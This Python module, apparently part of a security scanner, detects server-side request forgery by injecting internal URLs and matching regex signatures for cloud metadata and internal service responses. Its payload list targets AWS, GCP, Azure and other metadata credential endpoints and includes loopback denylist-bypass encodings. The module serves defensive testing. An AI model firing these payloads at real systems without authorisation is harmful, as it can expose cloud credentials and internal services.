"""In-band SSRF detection (cloud metadata / internal service disclosure).

Complements the crawler's out-of-band SSRF path (interactsh): where OOB proves a
blind fetch via a callback, this confirms SSRF *in-band* when the server fetches
an internal URL and reflects distinctive internal content into the response:

    cloud-metadata -- AWS/GCP/Azure instance-metadata service content appears
                      (IAM role names, ``ami-``/``i-`` ids, ``Metadata-Flavor:
                      Google`` / ``computeMetadata``, Azure ``"compute"`` doc).
    internal-svc   -- a well-known internal-only service banner/doc appears
                      (e.g. Docker/Consul/Kubernetes API JSON).

The response must disclose content that the payload (an internal URL) does NOT
contain, reflection-stripped and gated NEW-vs-baseline, so an echoed URL cannot
self-confirm. Blind SSRF (no reflected content) stays with the OOB path. Pure
helpers are offline testable.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from enum import Enum
from typing import Callable, List, Optional, Tuple

try:  # reuse canonical reflection stripper; fall back across import paths
    from vulnerability_verifier import _strip_reflection
except ImportError:  # pragma: no cover
    try:
        from core.vulnerability_verifier import _strip_reflection
    except ImportError:
        def _strip_reflection(response_text: str, payload: str) -> str:
            if not response_text or not payload:
                return response_text or ""
            import html as _html
            import urllib.parse as _url
            out = response_text
            for variant in {payload, _html.escape(payload), _url.quote(payload)}:
                if variant:
                    out = re.sub(re.escape(variant), ' ', out, flags=re.IGNORECASE)
            return out


class SSRFTechnique(str, Enum):
    CLOUD_METADATA = "cloud-metadata"
    INTERNAL_SERVICE = "internal-service"


# Distinctive internal/cloud content signatures. None is a substring of the
# payloads below (which only ever contain the internal URL), so matching them on
# the stripped, baseline-diffed body is sound.
_METADATA_SIGNATURES: List[Tuple[str, str]] = [
    # AWS IMDS — real instance/AMI id shapes + IAM creds doc
    (r'\bami-[0-9a-f]{8,17}\b', 'AWS AMI id (IMDS)'),
    (r'\bi-[0-9a-f]{8,17}\b', 'AWS instance id (IMDS)'),
    (r'"AccessKeyId"\s*:\s*"ASIA[0-9A-Z]{8,}', 'AWS STS creds (IMDS iam)'),
    (r'InstanceProfileArn|iam/security-credentials', 'AWS IAM metadata path'),
    # GCP metadata
    (r'Metadata-Flavor:\s*Google', 'GCP metadata header'),
    (r'computeMetadata/v1|"instance".*"serviceAccounts"', 'GCP compute metadata'),
    # Azure IMDS
    (r'"azEnvironment"|"vmId"\s*:\s*"[0-9a-f-]{36}"', 'Azure IMDS compute doc'),
    # Alibaba Cloud ECS IMDS: unique RAM path, not an AWS substring.
    (r'ram/security-credentials', 'Alibaba Cloud RAM creds (IMDS)'),
    # DigitalOcean metadata v1.json
    (r'"droplet_id"\s*:\s*\d+', 'DigitalOcean droplet metadata'),
    # Oracle Cloud Infrastructure: OCID resource prefix is OCI-specific.
    (r'"ocid1\.compartment\.oc\d', 'Oracle Cloud OCI metadata'),
    # OpenStack Nova metadata: meta_data doc with public keys.
    (r'"meta_data".*"public_keys"|"availability_zone".*"hostname"',
     'OpenStack Nova metadata'),
]
_INTERNAL_SIGNATURES: List[Tuple[str, str]] = [
    (r'"ApiVersion"\s*:\s*"[0-9.]+".*"Containers"', 'Docker Engine API'),
    (r'"kind"\s*:\s*"APIVersions"|"serverAddressByClientCIDRs"', 'Kubernetes API'),
    (r'"Config":\{.*"Server":\{.*"consul"', 'Consul agent API'),
    (r'<title>Redis', 'Redis (HTTP-smuggled banner)'),
]

# Internal targets to point the vulnerable fetcher at. First group hits every
# major cloud IMDS; second group varies loopback representation so a filter
# that blocks the canonical 127.0.0.1 / localhost string still gets probed.
# All URLs are kept out of _METADATA_SIGNATURES / _INTERNAL_SIGNATURES so
# reflection-stripping cannot accidentally wipe a signature match.
_SSRF_URLS = [
    # AWS IMDSv1/v2 + instance-identity doc
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/dynamic/instance-identity/document",
    # ECS Task-role creds (containerised AWS workloads)
    "http://169.254.170.2/v2/credentials/",
    # GCP compute metadata
    "http://metadata.google.internal/computeMetadata/v1/?recursive=true",
    # Azure IMDS: canonical + alternate IP
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    "http://168.63.129.16/metadata/instance?api-version=2021-02-01",
    # Alibaba Cloud ECS
    "http://100.100.100.200/latest/meta-data/",
    # Oracle Cloud Infrastructure
    "http://169.254.169.254/opc/v1/instance/",
    # DigitalOcean / OpenStack
    "http://169.254.169.254/metadata/v1.json",
    "http://169.254.169.254/openstack/latest/meta_data.json",
    # Loopback — canonical forms
    "http://127.0.0.1/",
    "http://localhost/",
    # Loopback — denylist bypass variants (ssrf.md "Alternate IP Representations"):
    # shortened dotted, decimal, hex, octal, IPv6 loopback and schema confusion.
    # Each can pass a filter the canonical form cannot.
    "http://127.1/",
    "http://2130706433/",
    "http://0x7f.0.0.1/",
    "http://0177.0.0.1/",
    "http://[::1]/",
    "http://[::ffff:127.0.0.1]/",
    "http://LoCaLhOsT/",
    "http:////localhost/",
]


@dataclass(frozen=True)
class SSRFFinding:
    technique: SSRFTechnique
    payload: str
    confidence: int
    evidence: str


def ssrf_payloads() -> List[str]:
    return list(_SSRF_URLS)


def confirm_ssrf(payload: str, response_text: str,
                 baseline_text: Optional[str] = None) -> Tuple[Optional[SSRFTechnique], str]:
    """Internal/cloud content appears that is NEW vs baseline and not reflected."""
    if not response_text:
        return None, ""
    stripped = _strip_reflection(response_text, payload)
    for pattern, desc in _METADATA_SIGNATURES:
        if re.search(pattern, stripped, re.I):
            if baseline_text and re.search(pattern, baseline_text, re.I):
                continue
            return SSRFTechnique.CLOUD_METADATA, f"internal content disclosed: {desc}"
    for pattern, desc in _INTERNAL_SIGNATURES:
        if re.search(pattern, stripped, re.I):
            if baseline_text and re.search(pattern, baseline_text, re.I):
                continue
            return SSRFTechnique.INTERNAL_SERVICE, f"internal service disclosed: {desc}"
    return None, ""


def probe_and_confirm_ssrf(
    inject: Callable[[str], Optional[str]],
    *,
    original_value: str = "",
    baseline_text: Optional[str] = None,
) -> Optional[SSRFFinding]:
    """Run the in-band SSRF process against an ``inject`` boundary. Blind SSRF
    (no reflected internal content) is handled by the crawler's OOB path, not
    here. Returns the FIRST confirmed :class:`SSRFFinding`, else None."""
    if baseline_text is None:
        baseline_text = inject(original_value or "x")
    for payload in ssrf_payloads():
        resp = inject(payload)
        if not resp:
            continue
        technique, evidence = confirm_ssrf(payload, resp, baseline_text)
        if technique:
            conf = 95 if technique == SSRFTechnique.CLOUD_METADATA else 85
            return SSRFFinding(technique, payload, conf, evidence)
    return None
